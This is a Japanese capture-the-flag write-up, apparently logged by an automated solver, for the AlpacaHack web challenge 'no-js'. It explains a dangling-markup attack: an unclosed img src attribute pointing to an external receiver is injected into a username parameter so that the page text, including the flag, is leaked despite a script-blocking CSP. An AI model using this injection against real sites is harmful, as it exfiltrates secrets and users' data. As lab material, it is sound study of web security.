# no-js

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily 未解答 (2026-12-01) |
| 問題番号 | no-js |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-12-01 15:59 JST） |
| Flag | `⟦answer:alpacahack-daily-未解答-2026-12-01/no-js.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | web |
| 問題URL | https://alpacahack.com/daily/challenges/no-js |
| METIS run | `71d96d8e46e74f0089c4ad4fac24dba7` |

## 概要

?username= の HTML 注入があるが、CSP で script が禁止されている問題。flag は注入箇所より後ろに描画される。

## 解法

<img src="{受信先}/x? と閉じない属性を注入し、次の " までの本文（flag を含む）を画像の URL として 外部受信先（webhook.site、マスター指定）へ送らせた（dangling markup）。

## 学び・再利用できる手法

- **script が使えないときは閉じない属性で後続の本文を漏らす**（web）: script-src が禁止でも、画像の読み込みが許されていれば <img src="https://受信先/? のように属性を閉じずに注入し、次の引用符までの本文を URL として送らせられる（dangling markup）。改行と < を両方含むと Chrome が遮断する点に注意する。
  - 適用条件: HTML 注入があり、秘密が注入箇所より後ろに描画され、img などの外部読み込みが許されている

## METISの記録

- 期間: 2026-12-01 15:15 JST 〜 2026-12-01 15:59 JST
- 使用アクション数: 3（official_flag_submission_browser ×1, read_only_artifact_analysis ×1, remote_service_solver_pipe ×1）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-12-01 15:59 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 390,276 | `bc1923ec8758ccdbf0920c62067555cf230055eefdcf64412720aeba2e6366ca` |
| 01-00-no-js.tar.gz | 22,945 | `6fa99029994b72f2e9b0e3e23cb4cd5bda302db797cc4320b1f482f692f81ebf` |
| .metis-remote/25406767e40945a88e18babf414b130e.recv | 279 | `d02199bfb016f659f57934e332e14052cddeb5c5a5422c1cd415df56f6d149e4` |

### 接続先

- 34.170.146.252:5326

<sub>METIS writeup — 更新: 2026-12-01 16:03 JST</sub>
